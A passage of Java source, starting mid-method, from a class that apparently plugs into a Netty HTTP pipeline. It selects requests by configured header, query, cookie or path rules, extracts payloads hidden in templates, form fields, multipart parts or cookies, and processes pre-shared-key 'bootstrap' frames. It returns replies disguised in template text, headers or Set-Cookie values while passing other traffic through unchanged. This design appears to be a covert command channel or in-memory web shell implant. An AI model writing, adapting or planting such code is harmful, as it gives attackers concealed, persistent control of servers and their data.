            int end = amp < 0 ? query.length() : amp;
            if (end > start) {
                String pair = query.substring(start, end);
                int eq = pair.indexOf('=');
                String key = eq < 0 ? pair : pair.substring(0, eq);
                String value = eq < 0 ? "" : pair.substring(eq + 1);
                try {
                    if (name.equals(URLDecoder.decode(key, "UTF-8"))) return URLDecoder.decode(value, "UTF-8");
                } catch (Exception ignored) {
                }
            }
            if (amp < 0) break;
            start = amp + 1;
        }
        return null;
    }
    private static String cookieValue(String header, String name) {
        if (header == null || name == null) return null;
        String[] parts = header.split(";");
        for (int i = 0; i < parts.length; i++) {
            String part = parts[i].trim();
            int eq = part.indexOf('=');
            if (eq > 0 && name.equals(part.substring(0, eq).trim())) return part.substring(eq + 1).trim();
        }
        return null;
    }
    private static boolean matchQuery(String query, String name, String op, String expected) {
        if (query == null || name == null) return false;
        int start = 0;
        while (start <= query.length()) {
            int amp = query.indexOf('&', start);
            int end = amp < 0 ? query.length() : amp;
            if (end > start) {
                String pair = query.substring(start, end);
                int eq = pair.indexOf('=');
                String key = eq < 0 ? pair : pair.substring(0, eq);
                String value = eq < 0 ? "" : pair.substring(eq + 1);
                try {
                    if (name.equals(URLDecoder.decode(key, "UTF-8")) && matchValue(URLDecoder.decode(value, "UTF-8"), op, expected)) return true;
                } catch (Exception ignored) {
                }
            }
            if (amp < 0) break;
            start = amp + 1;
        }
        return false;
    }
    protected static byte[] extractRawMultipartPart(byte[] raw, String fieldName, String contentType) {
        if (raw == null || contentType == null) return null;
        String lower = contentType.toLowerCase(Locale.ENGLISH);
        int boundaryIndex = lower.indexOf("boundary=");
        if (boundaryIndex < 0) return null;
        String boundary = contentType.substring(boundaryIndex + 9).trim();
        int semi = boundary.indexOf(';');
        if (semi >= 0) boundary = boundary.substring(0, semi).trim();
        if (boundary.length() >= 2 && boundary.charAt(0) == '"' && boundary.charAt(boundary.length() - 1) == '"') {
            boundary = boundary.substring(1, boundary.length() - 1);
        }
        byte[] marker;
        try { marker = ("--" + boundary).getBytes("ISO-8859-1"); } catch (Exception e) { return null; }
        int cursor = 0;
        while (true) {
            int markerPos = indexOf(raw, marker, cursor);
            if (markerPos < 0) return null;
            int partStart = markerPos + marker.length;
            if (partStart + 1 < raw.length && raw[partStart] == '-' && raw[partStart + 1] == '-') return null;
            if (partStart + 1 < raw.length && raw[partStart] == '\r' && raw[partStart + 1] == '\n') partStart += 2;
            int headerEnd = indexOf(raw, new byte[]{'\r','\n','\r','\n'}, partStart);
            if (headerEnd < 0) return null;
            String headers;
            try { headers = new String(raw, partStart, headerEnd - partStart, "ISO-8859-1"); } catch (Exception e) { return null; }
            String disposition = null;
            String[] lines = headers.split("\\r\\n");
            for (int i = 0; i < lines.length; i++) if (lines[i].toLowerCase(Locale.ENGLISH).startsWith("content-disposition:")) disposition = lines[i];
            String quoted = "name=\"" + fieldName + "\"";
            String unquoted = "name=" + fieldName;
            if (disposition != null && (disposition.toLowerCase(Locale.ENGLISH).indexOf(quoted.toLowerCase(Locale.ENGLISH)) >= 0 || disposition.toLowerCase(Locale.ENGLISH).indexOf(unquoted.toLowerCase(Locale.ENGLISH)) >= 0)) {
                int bodyStart = headerEnd + 4;
                int next = indexOf(raw, marker, bodyStart);
                if (next < 0) return null;
                int bodyEnd = next;
                if (bodyEnd >= 2 && raw[bodyEnd - 2] == '\r' && raw[bodyEnd - 1] == '\n') bodyEnd -= 2;
                byte[] part = new byte[bodyEnd - bodyStart];
                System.arraycopy(raw, bodyStart, part, 0, part.length);
                return part;
            }
            cursor = headerEnd + 4;
        }
    }
    private static int indexOf(byte[] haystack, byte[] needle, int from) {
        if (needle == null || needle.length == 0) return from;
        for (int i = from; i + needle.length <= haystack.length; i++) {
            int j = 0;
            while (j < needle.length && haystack[i + j] == needle[j]) j++;
            if (j == needle.length) return i;
        }
        return -1;
    }
    private static byte[] readStreamCapped(InputStream in, int initCap) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream(initCap);
        byte[] buf = new byte[8192];
        int total = 0;
        int n;
        while ((n = in.read(buf)) != -1) {
            total += n;
            if (total > cfgMaxEncodedBodyBytes()) {
                return null;
            }
            out.write(buf, 0, n);
        }
        if (total < NN_MIN_DUPLEX_SIZE) {
            return null;
        }
        return out.toByteArray();
    }
    private static byte[] decodeConfiguredPayload(byte[] value) {
        return decodeConfiguredPayloadRaw(value);
    }
    private static byte[] encodeConfiguredPayload(byte[] value, String encoding) {
        return encodeConfiguredPayloadRaw(value, encoding);
    }
    protected static byte[] encodeConfiguredPayloadRaw(byte[] value, String ignored) {
        return value == null ? new byte[0] : value;
    }
    protected static byte[] encodeConfiguredPayloadBase64(byte[] value, String ignored) {
        return utf8Bytes(encodeBase64(value == null ? new byte[0] : value));
    }
    protected static byte[] encodeConfiguredPayloadBase64Url(byte[] value, String ignored) {
        return utf8Bytes(encodeBase64Url(value == null ? new byte[0] : value));
    }
    protected static byte[] encodeConfiguredPayloadHex(byte[] value, String ignored) {
        if (value == null) return new byte[0];
        byte[] out = new byte[value.length * 2];
        for (int i = 0; i < value.length; i++) {
            out[i * 2] = (byte) Character.forDigit((value[i] >>> 4) & 15, 16);
            out[i * 2 + 1] = (byte) Character.forDigit(value[i] & 15, 16);
        }
        return out;
    }
    protected static byte[] utf8Bytes(String value) {
        if (value == null) return null;
        try { return value.getBytes("UTF-8"); } catch (Exception e) { return new byte[0]; }
    }
    private static String encodeBase64(byte[] value) {
        final char[] alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/".toCharArray();
        StringBuilder out = new StringBuilder((value.length * 4 + 2) / 3);
        int i = 0;
        while (i + 2 < value.length) { int a = value[i++] & 255, b = value[i++] & 255, c = value[i++] & 255; out.append(alphabet[a >>> 2]).append(alphabet[((a & 3) << 4) | (b >>> 4)]).append(alphabet[((b & 15) << 2) | (c >>> 6)]).append(alphabet[c & 63]); }
        int rem = value.length - i;
        if (rem == 1) { int a = value[i] & 255; out.append(alphabet[a >>> 2]).append(alphabet[(a & 3) << 4]).append("=="); }
        else if (rem == 2) { int a = value[i++] & 255, b = value[i] & 255; out.append(alphabet[a >>> 2]).append(alphabet[((a & 3) << 4) | (b >>> 4)]).append(alphabet[(b & 15) << 2]).append('='); }
        return out.toString();
    }
    protected boolean matchNettyRule(HttpRequest request, String location, String name, String op, String expected) {
        if ("content_type".equals(location) && isNettyStreamRequest(request)) return true;
        String contentType = request.headers().get(HttpHeaderNames.CONTENT_TYPE);
        String actual = "header".equals(location) ? request.headers().get(name)
                : "query".equals(location) ? queryValue(request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "", name)
                : "cookie".equals(location) ? cookieValue(request.headers().get(HttpHeaderNames.COOKIE), name)
                : "path".equals(location) ? request.uri().split("\\?", 2)[0]
                : "content_type".equals(location) ? contentType : null;
        return matchValue(actual, op, expected);
    }
    private static byte[] extractFormField(byte[] raw, String fieldName) {
        if (raw == null) return null;
        String text;
        try { text = new String(raw, "UTF-8"); } catch (Exception e) { return null; }
        String value = queryValue(text, fieldName);
        return value == null ? null : utf8Bytes(value);
    }
    protected void handleNnepNetty(final ChannelHandlerContext ctx, final HttpRequest request, final byte[] body) {
        if (!matchesNettyRequest(request)) {
            ctx.fireChannelRead(request);
            if (body != null) ctx.fireChannelRead(Unpooled.wrappedBuffer(body));
            return;
        }
        if (isNettyStreamRequest(request)) {
            callStreamBridge(new Object[]{"handle_http", ctx, request, body});
            return;
        }
        io.netty.util.ReferenceCountUtil.retain(request);
        Thread worker = new Thread(() -> {
            try {
                handleNnepNettyAsync(ctx, request, body);
            } finally {
                io.netty.util.ReferenceCountUtil.release(request);
            }
        });
        worker.setDaemon(true);
        worker.setContextClassLoader(getClass().getClassLoader());
        worker.start();
    }

    protected boolean callStreamBridge(Object[] command) {
        Object bridge = streamBridge;
        return bridge != null && bridge.equals(command);
    }

    protected boolean isNettyStreamRequest(HttpRequest request) {
        return callStreamBridge(new Object[]{"is_stream", request});
    }

    private void handleNnepNettyAsync(final ChannelHandlerContext ctx, final HttpRequest request, final byte[] body) {
        byte[] wire = body == null ? null : decodeNettyBody(request, body);
        byte[] responseBody = null;
        int status = 400;
        try {
            if (wire != null && wire.length >= NN_MIN_DUPLEX_SIZE && wire.length <= NN_MAX_FRAME_SIZE) {
                byte[][] holder = new byte[1][];
                status = 403;
                Object current = getConnector();
                if ((wire[3] & FLAG_DUPLEX) == 0) {
                    if (wire.length < NN_MIN_FRAME_SIZE) {
                        status = 400;
                    } else if (current == null || (wire[3] & FLAG_BOOTSTRAP) != 0) {
                        holder[0] = handleBootstrapFrame(wire, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
                    } else {
                        current.equals(new Object[]{"frame", wire, holder, Integer.valueOf((int) (System.currentTimeMillis() / 1000L))});
                    }
                } else if (current != null && callStreamBridge(new Object[]{"handle_duplex", wire,
                        ctx, request, duplexFormat(), holder}) && holder[0] == null) {
                    return;
                }
                if (holder[0] != null) {
                    responseBody = encodeNettyResponse(holder[0], request);
                    status = cfgRespStatus();
                }
            }
        } catch (Throwable error) {
            status = 500;
        }
        final byte[] output = responseBody;
        final int responseStatus = status;
        ctx.executor().execute(() -> writeNettyResponse(ctx, request, responseStatus, output));
    }

    private byte[] encodeNettyResponse(byte[] wire, HttpRequest request) {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        String carrier = cfgRespCarrierType();
        if ("template".equalsIgnoreCase(carrier)) {
            byte[] prefix = utf8Bytes(cfgRespTemplatePrefix());
            byte[] suffix = utf8Bytes(cfgRespTemplateSuffix());
            byte[] body = new byte[prefix.length + encoded.length + suffix.length];
            System.arraycopy(prefix, 0, body, 0, prefix.length);
            System.arraycopy(encoded, 0, body, prefix.length, encoded.length);
            System.arraycopy(suffix, 0, body, prefix.length + encoded.length, suffix.length);
            return body;
        }
        return encoded;
    }
    protected boolean matchesNettyRequest(HttpRequest request) {
        if (request == null) return false;
        if (cfgRequestMethod().length() > 0 && !cfgRequestMethod().equalsIgnoreCase(request.method().name())) return false;
        String contentType = request.headers().get(HttpHeaderNames.CONTENT_TYPE);
        if (cfgRequestContentType().length() > 0 && (contentType == null || !mediaType(contentType).equalsIgnoreCase(mediaType(cfgRequestContentType())))) return false;
        String[] rules = cfgReqMatchRules();
        for (int i = 0; rules != null && i + 3 < rules.length; i += 4) {
            String location = rules[i] == null ? "" : rules[i].toLowerCase();
            String name = rules[i + 1] == null ? "" : rules[i + 1];
            String op = rules[i + 2] == null ? "exact" : rules[i + 2].toLowerCase();
            String expected = rules[i + 3] == null ? "" : rules[i + 3];
            String actual = "header".equals(location) ? request.headers().get(name)
                    : "query".equals(location) ? queryValue(request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "", name)
                    : "cookie".equals(location) ? cookieValue(request.headers().get(HttpHeaderNames.COOKIE), name)
                    : "path".equals(location) ? request.uri().split("\\?", 2)[0]
                    : "content_type".equals(location) ? contentType : null;
            if (!matchValue(actual, op, expected)) return false;
        }
        if (rules != null && rules.length > 0) return true;
        if ("none".equalsIgnoreCase(cfgTrafficMode())) return true;
        if ("req_param".equalsIgnoreCase(cfgTrafficMode())) return matchQuery(request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "", cfgTrafficName(), "exact", cfgTrafficValue());
        String value = request.headers().get(cfgTrafficName());
        return value != null && (cfgTrafficValue().length() == 0 || value.indexOf(cfgTrafficValue()) >= 0);
    }
    protected boolean matchesNettyRequestNone(HttpRequest request) {
        return request != null && matchesNettyRequestShape(request);
    }
    protected boolean matchesNettyRequestHeader(HttpRequest request) {
        if (request == null || !matchesNettyRequestShape(request)) return false;
        String value = request.headers().get(cfgTrafficName());
        return value != null && (cfgTrafficValue().length() == 0 || value.indexOf(cfgTrafficValue()) >= 0);
    }
    protected boolean matchesNettyRequestQuery(HttpRequest request) {
        if (request == null || !matchesNettyRequestShape(request)) return false;
        String query = request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "";
        return matchQuery(query, cfgTrafficName(), "exact", cfgTrafficValue());
    }
    protected boolean matchesNettyRequestRules(HttpRequest request) {
        if (request == null || !matchesNettyRequestShape(request)) return false;
        String contentType = request.headers().get(HttpHeaderNames.CONTENT_TYPE);
        String[] rules = cfgReqMatchRules();
        for (int i = 0; rules != null && i + 3 < rules.length; i += 4) {
            String location = rules[i] == null ? "" : rules[i].toLowerCase();
            String name = rules[i + 1] == null ? "" : rules[i + 1];
            String op = rules[i + 2] == null ? "exact" : rules[i + 2].toLowerCase();
            String expected = rules[i + 3] == null ? "" : rules[i + 3];
            String actual = "header".equals(location) ? request.headers().get(name)
                    : "query".equals(location) ? queryValue(request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "", name)
                    : "cookie".equals(location) ? cookieValue(request.headers().get(HttpHeaderNames.COOKIE), name)
                    : "path".equals(location) ? request.uri().split("\\?", 2)[0]
                    : "content_type".equals(location) ? contentType : null;
            if ("content_type".equals(location) && isNettyStreamRequest(request)) continue;
            if (!matchValue(actual, op, expected)) return false;
        }
        return true;
    }
    private boolean matchesNettyRequestShape(HttpRequest request) {
        if (isNettyStreamRequest(request)) return true;
        if (cfgRequestMethod().length() > 0 && !cfgRequestMethod().equalsIgnoreCase(request.method().name())) return false;
        String contentType = request.headers().get(HttpHeaderNames.CONTENT_TYPE);
        return cfgRequestContentType().length() == 0 || (contentType != null
                && mediaType(contentType).equalsIgnoreCase(mediaType(cfgRequestContentType())));
    }
    protected boolean matchesNettyRequestShapeAny(HttpRequest request) {
        return request != null;
    }
    protected boolean matchesNettyRequestShapeMethod(HttpRequest request) {
        return request != null && (isNettyStreamRequest(request)
                || cfgRequestMethod().equalsIgnoreCase(request.method().name()));
    }
    protected boolean matchesNettyRequestShapeContent(HttpRequest request) {
        if (request == null) return false;
        if (isNettyStreamRequest(request)) return true;
        String contentType = request.headers().get(HttpHeaderNames.CONTENT_TYPE);
        return contentType != null && mediaType(contentType).equalsIgnoreCase(mediaType(cfgRequestContentType()));
    }
    protected boolean matchesNettyRequestShapeMethodContent(HttpRequest request) {
        return matchesNettyRequestShapeMethod(request) && matchesNettyRequestShapeContent(request);
    }
    protected byte[] decodeNettyBody(HttpRequest request, byte[] body) {
        String carrier = cfgRequestCarrierType();
        if ("template".equalsIgnoreCase(carrier)) body = extractAnchored(body, cfgReqLeftAnchor(), cfgReqRightAnchor());
        if ("form_field".equalsIgnoreCase(carrier)) body = extractFormField(body, cfgRequestFieldName());
        if ("multipart_field".equalsIgnoreCase(carrier)) body = extractRawMultipartPart(body, cfgRequestFieldName(), request.headers().get(HttpHeaderNames.CONTENT_TYPE));
        if ("header".equalsIgnoreCase(carrier)) body = utf8Bytes(request.headers().get(cfgRequestFieldName()));
        if ("query".equalsIgnoreCase(carrier)) body = utf8Bytes(queryValue(request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "", cfgRequestFieldName()));
        if ("cookie".equalsIgnoreCase(carrier)) body = utf8Bytes(request.headers().get(HttpHeaderNames.COOKIE));
        return decodeConfiguredPayload(body);
    }
    protected byte[] decodeNettyBodyRaw(HttpRequest request, byte[] body) {
        return body;
    }
    protected byte[] decodeNettyBodyTemplate(HttpRequest request, byte[] body) {
        return decodeConfiguredPayload(extractAnchored(body, cfgReqLeftAnchor(), cfgReqRightAnchor()));
    }
    protected byte[] decodeNettyBodyFormField(HttpRequest request, byte[] body) {
        return decodeConfiguredPayload(extractFormField(body, cfgRequestFieldName()));
    }
    protected byte[] decodeNettyBodyMultipartField(HttpRequest request, byte[] body) {
        return decodeConfiguredPayload(extractRawMultipartPart(body, cfgRequestFieldName(), request.headers().get(HttpHeaderNames.CONTENT_TYPE)));
    }
    protected byte[] decodeNettyBodyHeader(HttpRequest request, byte[] body) {
        return decodeConfiguredPayload(utf8Bytes(request.headers().get(cfgRequestFieldName())));
    }
    protected byte[] decodeNettyBodyQuery(HttpRequest request, byte[] body) {
        String query = request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "";
        return decodeConfiguredPayload(utf8Bytes(queryValue(query, cfgRequestFieldName())));
    }
    protected byte[] decodeNettyBodyCookie(HttpRequest request, byte[] body) {
        return decodeConfiguredPayload(utf8Bytes(cookieValue(request.headers().get(HttpHeaderNames.COOKIE), cfgRequestFieldName())));
    }
    protected void writeNettyResponse(ChannelHandlerContext ctx, HttpRequest request, int status, byte[] body) {
        byte[] value = body == null ? new byte[0] : body;
        String responseCarrier = cfgRespCarrierType();
        String responseHeaderValue = null;
        if (body != null && ("header".equalsIgnoreCase(responseCarrier) || "cookie".equalsIgnoreCase(responseCarrier))) {
            if (body.length > 4096) {
                status = 500;
                value = new byte[0];
            } else {
                responseHeaderValue = new String(body, java.nio.charset.Charset.forName("UTF-8"));
                value = new byte[0];
            }
        }
        FullHttpResponse response = new DefaultFullHttpResponse(HttpVersion.HTTP_1_1, HttpResponseStatus.valueOf(status), Unpooled.wrappedBuffer(value));
        response.headers().set(HttpHeaderNames.CONTENT_TYPE, body == null ? "application/octet-stream" : cfgRespContentType());
        response.headers().setInt(HttpHeaderNames.CONTENT_LENGTH, value.length);
        if (!cfgRespHasCacheControl()) response.headers().set(HttpHeaderNames.CACHE_CONTROL, "no-store");
        String[] headers = cfgRespHeaders();
        for (int i = 0; headers != null && i + 1 < headers.length; i += 2) response.headers().set(headers[i], headers[i + 1]);
        if (responseHeaderValue != null) {
            if ("header".equalsIgnoreCase(responseCarrier)) response.headers().set(cfgRespCarrierField(), responseHeaderValue);
            else response.headers().set(HttpHeaderNames.SET_COOKIE, cfgRespCarrierField() + "=" + responseHeaderValue + "; Path=/; HttpOnly");
        }
        flushNettyResponse(ctx, response);
    }
    protected byte[] encodeNettyResponseRaw(byte[] wire, HttpRequest request) {
        return encodeConfiguredPayload(wire, null);
    }
    protected byte[] encodeNettyResponseTemplate(byte[] wire, HttpRequest request) {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        byte[] prefix = utf8Bytes(cfgRespTemplatePrefix());
        byte[] suffix = utf8Bytes(cfgRespTemplateSuffix());
        byte[] body = new byte[prefix.length + encoded.length + suffix.length];
        System.arraycopy(prefix, 0, body, 0, prefix.length);
        System.arraycopy(encoded, 0, body, prefix.length, encoded.length);
        System.arraycopy(suffix, 0, body, prefix.length + encoded.length, suffix.length);
        return body;
    }
    protected byte[] encodeNettyResponseHeader(byte[] wire, HttpRequest request) {
        return encodeConfiguredPayload(wire, null);
    }
    protected byte[] encodeNettyResponseCookie(byte[] wire, HttpRequest request) {
        return encodeConfiguredPayload(wire, null);
    }
    protected void writeNettyResponseRaw(ChannelHandlerContext ctx, HttpRequest request, int status, byte[] body) {
        writeNettyResponseBody(ctx, status, body);
    }
    protected void writeNettyResponseTemplate(ChannelHandlerContext ctx, HttpRequest request, int status, byte[] body) {
        writeNettyResponseBody(ctx, status, body);
    }
    protected void writeNettyResponseHeader(ChannelHandlerContext ctx, HttpRequest request, int status, byte[] body) {
        if (body == null) {
            writeNettyResponseBody(ctx, status, null);
            return;
        }
        if (body != null && body.length > 4096) {
            writeNettyResponseBody(ctx, 500, null);
            return;
        }
        writeNettyResponseHeaderBody(ctx, status, new String(body == null ? new byte[0] : body, java.nio.charset.Charset.forName("UTF-8")));
    }
    protected void writeNettyResponseCookie(ChannelHandlerContext ctx, HttpRequest request, int status, byte[] body) {
        if (body == null) {
            writeNettyResponseBody(ctx, status, null);
            return;
        }
        if (body != null && body.length > 4096) {
            writeNettyResponseBody(ctx, 500, null);
            return;
        }
        writeNettyResponseCookieBody(ctx, status, new String(body == null ? new byte[0] : body, java.nio.charset.Charset.forName("UTF-8")));
    }
    private void writeNettyResponseBody(ChannelHandlerContext ctx, int status, byte[] body) {
        byte[] value = body == null ? new byte[0] : body;
        FullHttpResponse response = new DefaultFullHttpResponse(HttpVersion.HTTP_1_1, HttpResponseStatus.valueOf(status), Unpooled.wrappedBuffer(value));
        response.headers().set(HttpHeaderNames.CONTENT_TYPE, cfgRespContentType());
        response.headers().setInt(HttpHeaderNames.CONTENT_LENGTH, value.length);
        if (!cfgRespHasCacheControl()) response.headers().set(HttpHeaderNames.CACHE_CONTROL, "no-store");
        String[] headers = cfgRespHeaders();
        for (int i = 0; headers != null && i + 1 < headers.length; i += 2) response.headers().set(headers[i], headers[i + 1]);
        flushNettyResponse(ctx, response);
    }
    private void writeNettyResponseHeaderBody(ChannelHandlerContext ctx, int status, String value) {
        FullHttpResponse response = new DefaultFullHttpResponse(HttpVersion.HTTP_1_1, HttpResponseStatus.valueOf(status), Unpooled.wrappedBuffer(new byte[0]));
        response.headers().set(HttpHeaderNames.CONTENT_TYPE, cfgRespContentType());
        response.headers().setInt(HttpHeaderNames.CONTENT_LENGTH, 0);
        if (!cfgRespHasCacheControl()) response.headers().set(HttpHeaderNames.CACHE_CONTROL, "no-store");
        String[] headers = cfgRespHeaders();
        for (int i = 0; headers != null && i + 1 < headers.length; i += 2) response.headers().set(headers[i], headers[i + 1]);
        response.headers().set(cfgRespCarrierField(), value);
        flushNettyResponse(ctx, response);
    }
    private void writeNettyResponseCookieBody(ChannelHandlerContext ctx, int status, String value) {
        FullHttpResponse response = new DefaultFullHttpResponse(HttpVersion.HTTP_1_1, HttpResponseStatus.valueOf(status), Unpooled.wrappedBuffer(new byte[0]));
        response.headers().set(HttpHeaderNames.CONTENT_TYPE, cfgRespContentType());
        response.headers().setInt(HttpHeaderNames.CONTENT_LENGTH, 0);
        if (!cfgRespHasCacheControl()) response.headers().set(HttpHeaderNames.CACHE_CONTROL, "no-store");
        String[] headers = cfgRespHeaders();
        for (int i = 0; headers != null && i + 1 < headers.length; i += 2) response.headers().set(headers[i], headers[i + 1]);
        response.headers().set(HttpHeaderNames.SET_COOKIE, cfgRespCarrierField() + "=" + value + "; Path=/; HttpOnly");
        flushNettyResponse(ctx, response);
    }
    private static void flushNettyResponse(ChannelHandlerContext ctx, FullHttpResponse response) {
        ctx.writeAndFlush(response);
        if (!ctx.channel().config().isAutoRead()) ctx.read();
    }
    protected static byte[] decodeHex(String hex, int expected) {
        if (hex == null || hex.length() != expected * 2) {
            throw new IllegalArgumentException("invalid hexadecimal value length");
        }
        byte[] value = new byte[expected];
        for (int i = 0; i < expected; i++) {
            int hi = Character.digit(hex.charAt(i * 2), 16);
            int lo = Character.digit(hex.charAt(i * 2 + 1), 16);
            if (hi < 0 || lo < 0) {
                throw new IllegalArgumentException("invalid hexadecimal character");
            }
            value[i] = (byte) ((hi << 4) | lo);
        }
        return value;
    }
}
